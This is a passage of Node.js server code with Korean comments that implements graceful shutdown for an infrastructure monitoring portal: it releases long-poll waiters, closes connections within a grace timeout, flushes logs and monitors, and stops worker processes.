  // 키볼트: 저장 방식이 ‘암호화’ 면 베어메탈 서버의 비밀번호를 기동 때 옮긴다(첫 수집 · 첫 화면을 기다리지 않게 · 이미 옮겼으면 등록부와 맞는지만 본다).
  try { bmVaultStatus(); } catch { /* 이전 실패가 기동을 막지 않게 — 상태는 설정 › 보안 › 키볼트가 말한다 */ }
});
startMappingExpiry(); // remove ephemeral quick-connect mappings 1 day after last use

// 성능점검 종료 정리 — CSV 배치 버퍼와 저장소 디바운스를 flush 한 뒤 워커를 정리한다.
// 이걸 빼면 마지막 배치(최대 200ms 분량 로그·설정 변경)가 재시작에서 유실된다.
const svcmonShutdown = () => {
  try { closeCsvLog(); } catch { /* noop */ }
  try { flushSvcmonStore(); } catch { /* noop */ }
  try { closeSvcmonPool(); } catch { /* noop */ }
};
/**
 * 정상 종료(v2.447, 감사 I3) — 예전에는 곧바로 process.exit(0) 이라 **진행 중인 HTTP 응답이 잘렸다**.
 * 업그레이드 재시작이 잦은 배포라 그 순간의 요청이 실패로 보였다. 이제
 *  ① 새 연결 수락을 멈추고(server.close) ② 진행 중 응답이 끝나기를 기다린 뒤 ③ 종료한다.
 * 걸린 연결(keep-alive·SSE·WS) 때문에 무한 대기하지 않도록 상한(기본 8초)을 둔다 —
 * systemd 의 TimeoutStopSec 보다 짧아야 SIGKILL 로 잘리지 않는다.
 *
 * ⚠ v2.456 — 위 상한을 **매번 통째로 쓰고 있었다**(운영 실측: stop 8.2초 + start 1.0초).
 * 원인은 RMA 롱폴이다: 엣지가 최대 55초짜리 폴로 HTTP 연결을 열어 두는데(`routes/central.js`),
 * 법인 수만큼 그 연결이 살아 있고 `server.close()` 는 **전부 닫혀야** 콜백을 부른다.
 * 그래서 종료 순서를 이렇게 고쳤다:
 *   ⓐ 롱폴 대기자를 즉시 깨우고(releaseAllWaiters) — 각 폴이 '잡 없음'으로 바로 응답하고 닫힌다
 *   ⓑ server.close() + 유휴 keep-alive 정리
 *   ⓒ 그래도 남은 연결(WS 터널·전송 중 응답)은 짧은 지연 뒤 강제로 끊는다(closeAllConnections)
 * 잡을 잃지 않는다 — 깨어난 폴은 claim 하지 않고, 큐에 남은 잡은 다음 폴이 가져간다.
 */
import { releaseAllWaiters as releaseRmaWaiters } from './rma/jobs.js'; // 종료 시 롱폴 해제(v2.456)
setDigestPoller(bareosPollerStatus);   // 요약 메일이 법인별 Director 조회 성공 여부를 본다(digest 가 poller 를 import 하면 순환)
setDrPollDirs(() => bareosPollerStatus().directors || {});   // 재해 복구 실행기의 점검(Director 조회 상태)

const SHUTDOWN_GRACE_MS = Math.max(1000, Math.min(60_000, Number(process.env.SHUTDOWN_GRACE_MS) || 8000));
let shuttingDown = false;
// v2.604(감사 TIM2604-01): 앱 내 업그레이드 재시작도 이 경로를 탄다(upgrade.js restartProcess — 등록으로 받는다).
//   beforeExit 는 process.exit 직전에 부른다(비-systemd 재시작이 새 프로세스를 포트가 닫힌 뒤 띄운다).
//   이미 종료 중이면 훅만 더한다 — 먼저 온 SIGTERM 때문에 재시작 요청이 사라지지 않게.
const exitHooks = [];
const gracefulExit = (signal, { beforeExit } = {}) => {
  if (typeof beforeExit === 'function') exitHooks.push(beforeExit);
  if (shuttingDown) return;            // 두 번째 시그널은 무시(중복 종료 경로 방지)
  shuttingDown = true;
  console.log(`[shutdown] ${signal} 수신 — 새 연결을 멈추고 진행 중 요청을 마무리합니다(최대 ${Math.round(SHUTDOWN_GRACE_MS / 1000)}초).`);
  // v2.591 L7: CSV 결과 로그 스트림이 디스크까지 비워질 때를 기다린 뒤 종료한다(상한 2초 — 유예 안쪽).
  let exiting = false;
  const done = (code) => {
    if (exiting) return;
    exiting = true;
    // v3.78: 데모용 보안 서비스 자식(있으면)도 함께 끝낸다 — SIGTERM 후 1.5초(DB 를 닫고 소켓을 치운다), 넘으면 SIGKILL. systemd 단위면 할 일 없음.
    // 수집 작업자(collectWorker/)도 함께 끝낸다 — shutdown 말 + SIGTERM, 1.5초 넘으면 SIGKILL(감독 stop). 다시 띄우지 않는다.
    //   통로가 끊기면 작업자가 스스로 끝나지만(child.js), 끝난 것을 확인하고 나가야 옛 코드의 작업자가 새 포탈과 겹쳐 돌지 않는다.
    Promise.all([closeCsvLogAsync(2000).catch(() => {}), stopOssecService({ waitMs: 1500 }).catch(() => {}), collectSupervisor.shutdown().catch(() => {})]).finally(() => {
      svcmonShutdown();
      // v2.964: Ping 연속 측정 — 진행 중이던 요약 창을 버리지 않고 쓴다(DB 가 열려 있으면 동기 쓰기).
      try { stopPingMonitor(); } catch (e) { console.warn(`[shutdown] Ping 모니터 정지 실패: ${e?.message || e}`); }
      // v2.976: 집중 모니터링 — 열린 분을 닫아 DB 에 쓴다(이미 열린 DB 일 때만 · 동기). 엣지 워커는 수집기를 닫는다.
      try { stopFocusMonWorker(); stopFocusMon(); } catch (e) { console.warn(`[shutdown] 집중 모니터링 정지 실패: ${e?.message || e}`); }
      // v3.9.0: SSH 키 사용 기록 — 메모리에 모아 30초 뒤 쓰므로 종료 직전 남은 것을 쓴다(동기 · 작다).
      try { flushKeyUsage(); } catch (e) { console.warn(`[shutdown] 키 사용 기록 쓰기 실패: ${e?.message || e}`); }
      // 2026-11-27(7회차 R7-1): 랙 가림 재료 — 파일 쓰기가 밀린 값(메모리에만 있다)을 쓴다. 조각마다 잠금을 1.5초까지 기다린다(유예 안쪽 · 못 쓰면 경고).
      try { flushRackMaskOnExit(); } catch (e) { console.warn(`[shutdown] 랙 가림 재료 쓰기 실패: ${e?.message || e}`); }
      for (const h of exitHooks) { try { h(); } catch (e) { console.warn(`[shutdown] 종료 훅 실패: ${e?.message || e}`); } }
      process.exit(code);
    });
  };
  const timer = setTimeout(() => {
    console.warn('[shutdown] 유예 시간 초과 — 남은 연결을 끊고 종료합니다.');
    done(0);
  }, SHUTDOWN_GRACE_MS);
  timer.unref?.();
  // ⓒ 진행 중 요청에 마무리할 시간을 주되, 오래 걸리는 연결(WS 터널·대용량 내려받기) 때문에
  // 유예 전체를 기다리지 않는다. 기본 1.5초 — 일반 API 응답은 그 안에 끝난다.
  const HARD_MS = Math.max(200, Math.min(SHUTDOWN_GRACE_MS - 200, Number(process.env.SHUTDOWN_HARD_MS) || 1500));
  const hard = setTimeout(() => {
    try { server.closeAllConnections?.(); } catch { /* Node 18.2 미만이면 없다 */ }
  }, HARD_MS);
  hard.unref?.();
  // ⓐ 롱폴 먼저 해제 — 이게 없으면 아래 server.close() 가 최대 55초짜리 폴을 기다린다.
  let woken = 0;
  try { woken = releaseRmaWaiters(); } catch { /* 종료 경로에서 실패해도 계속 진행 */ }
  if (woken) console.log(`[shutdown] RMA 롱폴 ${woken}건 해제`);
  try {
    server.close(() => { clearTimeout(timer); clearTimeout(hard); console.log('[shutdown] 진행 중 요청 완료 — 정상 종료'); done(0); });
    server.closeIdleConnections?.();   // keep-alive 유휴 소켓은 즉시 정리(Node 18.2+)
  } catch { clearTimeout(timer); clearTimeout(hard); done(0); }
};
setShutdownHandler(gracefulExit);
// 2026-12-16(설계 docs/design/cpu-stability R3-B): 로컬 수집 프로세스는 스스로 업그레이드하지 않고(config.js) 앱 디렉터리의 버전이 바뀌면 끝난다 —
//   systemd(Restart=always)가 새 코드로 다시 띄운다. 중앙 · 일반 엣지에서는 돌지 않는다.
if (config.localCollector) {
  try {
    startFollowAppVersion({ running: currentVersion(), file: appPackageJsonPath(), onExit: () => gracefulExit('app-version-changed') });
    console.log(`[local-collector] 로컬 수집 프로세스로 기동 — ${config.listenHost || '모든 인터페이스'}:${config.port} · 자동 업그레이드 끔(중앙 업그레이드를 따라 재시작) · 중앙 ${config.agent?.centralUrl || '(CENTRAL_URL 없음)'}`);
  } catch (e) { console.warn(`[local-collector] 버전 따라가기 시작 실패: ${e?.message || e}`); }
}
export { gracefulExit };
process.on('SIGTERM', () => gracefulExit('SIGTERM'));
process.on('SIGINT', () => gracefulExit('SIGINT'));
process.on('exit', svcmonShutdown);
